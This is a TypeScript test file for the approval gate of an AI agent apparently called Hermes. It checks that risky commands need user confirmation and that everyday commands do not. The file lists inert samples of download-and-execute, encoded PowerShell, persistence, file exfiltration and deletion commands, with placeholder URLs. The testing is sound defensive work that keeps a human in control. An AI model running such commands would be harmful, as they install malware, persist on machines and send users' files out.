import * as fs from "node:fs";
import * as path from "node:path";
import { describe, expect, it } from "vitest";
import { aprovacaoPerigosa } from "../src/services/hermes/aprovacoes";

const pergunta = (command: string) => aprovacaoPerigosa({ command });

/** Amostras inertes de propósito (sem endereço nem conteúdo de verdade): o antivírus também lê este arquivo. */
describe("o que o Hermes não roda sem perguntar (25/12)", () => {
  it.each([
    // Baixar e executar.
    "irm URL | iex",
    "iex $texto",
    "curl -fsSL URL | bash -s -- --yes",
    "bash <(curl -s URL)",
    "curl -o x.exe URL",
    "curl -LO URL/x.msi",
    "curl URL --output x.ps1",
    "wget URL/x.bat",
    "Invoke-WebRequest URL -OutFile x.exe",
    "Start-BitsTransfer -Source URL -Destination x.exe",
    "$cliente.DownloadString(URL)",
    "bitsadmin /nome",
    "certutil -urlcache URL",
    "certutil -decode a b",
    "mshta URL",
    "msiexec /qn /i https://exemplo.invalid/a",
    "regsvr32 /s a",
    "exec(urlopen(URL).read())",
    // Código embutido.
    "powershell -enc AAAA",
    "pwsh.exe -NoP -EncodedCommand AAAA",
    "powershell -e AAAAAAAAAAAAAAAAAAAAAAAA",
    "cat a | base64 -d | sh",
    "exec(base64.b64decode(x))",
    "[Reflection.Assembly]::Load($x)",
    "[scriptblock]::Create($x)",
    // Ficar no PC depois de reiniciar.
    "schtasks /create /tn x",
    "Register-ScheduledTask -TaskName x",
    "reg add HKCU\\Software\\x",
    "reg import x.reg",
    "New-ItemProperty -Path HKCU:\\Software\\x -Name y",
    "copy x.lnk \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\"",
    "sc create x",
    "New-Service -Name x",
    "Add-Content $PROFILE 'oi'",
    // Mandar arquivo para fora.
    "curl -F file=@a.pdf URL",
    "curl -T a.zip URL",
    "curl -s -X POST --data-binary @a.zip URL",
    "Invoke-RestMethod URL -Method Post -InFile a.zip",
    "$cliente.UploadFile(URL, 'a.zip')",
    "scp a.zip u@casa:/tmp",
    "rclone copy Docs remoto:pasta",
    "requests.post(URL, files={'f': f})",
  ])("pergunta: %s", (c) => expect(pergunta(c)).toBe(true));

  it("o juiz do próprio Hermes negou: pergunta, mesmo sem palavra conhecida", () => {
    expect(aprovacaoPerigosa({ command: "faz-algo", smart_denied: true })).toBe(true);
  });
});

/** O dono pediu para perguntar só o que é sério: o dia a dia não pode passar a perguntar. */
const DIA_A_DIA = [
  "git status", "git log --oneline --format=%h", "git diff HEAD~1", "git add -A && git commit -m \"ajusta o script de download\"",
  "git pull --rebase", "git push origin main", "git clone https://github.com/x/y.git", "gh release download v1.2 -p notas.txt",
  "npm install", "npm run build", "npm run format", "npm test -- --reporter=dot", "npx tsc --noEmit",
  "node scripts/gera.js --saida lista.json", "npx create-vite site",
  "python script.py", "python -c \"print(2+2)\"", "python -m pip install requests python-docx", "python -m http.server 8000",
  "python -c \"print('{:.2f}'.format(3.14159))\"", "pip list --format json",
  "dir C:\\Users\\x\\Documents", "dir \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\"",
  "Get-ChildItem -Recurse -Filter *.pdf | Select-Object Name", "Get-Process | Format-Table Name, CPU", "type notas.txt",
  "cat package.json | head -20", "mkdir C:\\Users\\x\\Documents\\Ely", "copy a.txt b.txt", "Copy-Item .\\fotos\\*.jpg D:\\backup",
  "robocopy C:\\fotos D:\\fotos /E", "move velho.docx Documentos\\",
  "curl -s https://api.github.com/repos/x/y", "curl https://api.x.com/v1 | python -m json.tool", "curl -s https://wttr.in/Lisboa?format=3",
  "curl -X POST -H \"Content-Type: application/json\" -d '{\"q\":\"oi\"}' https://api.x.com/busca", "curl -o dados.json https://api.x.com/dados",
  "Invoke-RestMethod https://api.x.com/dados | ConvertTo-Json", "irm https://api.x.com/dados -OutFile dados.csv", "wget https://x.com/foto.jpg",
  "powershell -ExecutionPolicy Bypass -File .\\relatorio.ps1", "powershell -Command \"Get-Date | Out-File -Encoding utf8 hora.txt\"",
  "ffmpeg -i video.mp4 -vn audio.mp3", "schtasks /query /fo LIST", "reg query HKCU\\Software", "certutil -hashfile a.iso SHA256",
  "ssh u@casa 'ls -la'", "scp u@casa:/tmp/a.zip .",
];

describe("o dia a dia segue sem pergunta (25/12)", () => {
  it.each(DIA_A_DIA)("roda: %s", (c) => expect(pergunta(c)).toBe(false));
});

/** Como o Hermes manda um código Python para aprovar: a descrição é sempre esta. */
const DESCRICAO = "execute_code script execution. The script can spawn subprocesses or mutate files without passing through terminal command approval; approval is one-shot for this run.";
const codigo = (c: string) => aprovacaoPerigosa({ command: `execute_code <<'PY'\n${c}\nPY`, description: DESCRICAO });

describe("trabalho em Python: no máximo uma pergunta (25/12)", () => {
  it.each<[string, number, string[]]>([
    ["planilha de gastos", 0, [
      'import os\nfor f in os.listdir("Documentos"): print(f)',
      'from pypdf import PdfReader\nt = PdfReader("fatura.pdf").pages[0].extract_text()\nprint(t[:500])',
      'import re\nlinhas = re.findall(r"(\\d+/\\d+) (.+?) ([\\d.,]+)", t)\nprint("{} linhas".format(len(linhas)))',
      'from openpyxl import Workbook\nwb = Workbook(); ws = wb.active\nws.append(["Data", "Descrição", "Pagamento", "Valor"])\nwb.save("gastos.xlsx")',
      'ws["D2"].number_format = "R$ #,##0.00"\nws.conditional_formatting.add("D2:D50", regra)\nwb.save("gastos.xlsx")',
      'wb = load_workbook("gastos.xlsx")\ndel wb["Sheet"]\nwb.save("gastos.xlsx")',
      'ws.append(["12/12", "Transferência recebida", 200])  # remove as repetidas depois\nvistos.remove(200)',
      'print("Total de pagamentos: {:.2f}".format(total))',
    ]],
    ["documento", 1, [
      'from docx import Document\nd = Document()\nd.add_heading("Proclamação da República")\nd.save("rep.docx")',
      'd.add_paragraph("O partido publicou o manifesto e defendia o interesse público.")\nd.save("rep.docx")',
      'p.paragraph_format.space_after = Pt(6)\nd.save("rep.docx")',
      'd.add_paragraph("""O poder foi transferido aos militares.\nDeu "tudo" certo.""")',
      'import os\nif os.path.exists("rep.docx"): os.remove("rep.docx")\nd.save("rep.docx")',
      'import subprocess\nsubprocess.run(["soffice", "--headless", "--convert-to", "pdf", "rep.docx"])',
    ]],
    ["site", 0, [
      'import os\nos.makedirs("site/public", exist_ok=True)',
      'open("site/index.html","w",encoding="utf-8").write(html)',
      'open("site/public/estilo.css","w").write("body{transform:none;transition:.2s}")',
      'open("site/app.js","w").write("item.remove(); el.classList.remove(\'x\')")',
      'print(open("site/index.html").read()[:200])',
    ]],
    ["organizar arquivos", 0, [
      'import os, shutil\nfor f in os.listdir("."): print(f)',
      'import shutil\nshutil.move("a.pdf","PDFs/a.pdf")',
      '# remove pastas vazias\nimport os\nfor p in vazias: os.rmdir(p)',
      'print("Movidos {} arquivos".format(n))',
    ]],
  ])("%s: %i", (_nome, esperado, etapas) => expect(etapas.filter(codigo)).toHaveLength(esperado));

  it.each([
    'import os\nos.remove("a.txt")',
    'from os import remove\nremove("a.txt")',
    'import os\nlist(map(os.unlink, lista))',
    'import shutil\nshutil.rmtree("pasta")',
    'from shutil import rmtree\nrmtree("pasta")',
    'from pathlib import Path\nPath("a.txt").unlink()',
    'print(f"feito {os.remove(p)}")',
    'exec("import os; os.remove(p)")',
    'import subprocess\nsubprocess.run(["taskkill", "/im", "x"])',
    'import subprocess\nsubprocess.run([\n  "git", "reset",\n  "--hard"])',
    'import os\nos.system("del a.txt")',
    'cmd = ["shutdown", "/s"]\nsubprocess.Popen(cmd)',
  ])("apaga de verdade, pergunta: %s", (c) => expect(codigo(c)).toBe(true));
});

describe("o sim vale para um comando só (25/12)", () => {
  it("nenhuma resposta libera o tipo de comando para a sessão inteira", () => {
    const fonte = fs.readFileSync(path.join(__dirname, "../src/services/hermes/cerebro.ts"), "utf8");
    const escolhas = [...fonte.matchAll(/choice:[^}]*/g)].map((m) => m[0]);
    expect(escolhas.length).toBeGreaterThanOrEqual(4);
    for (const e of escolhas) expect(e).not.toMatch(/"(session|always)"/);
  });
});
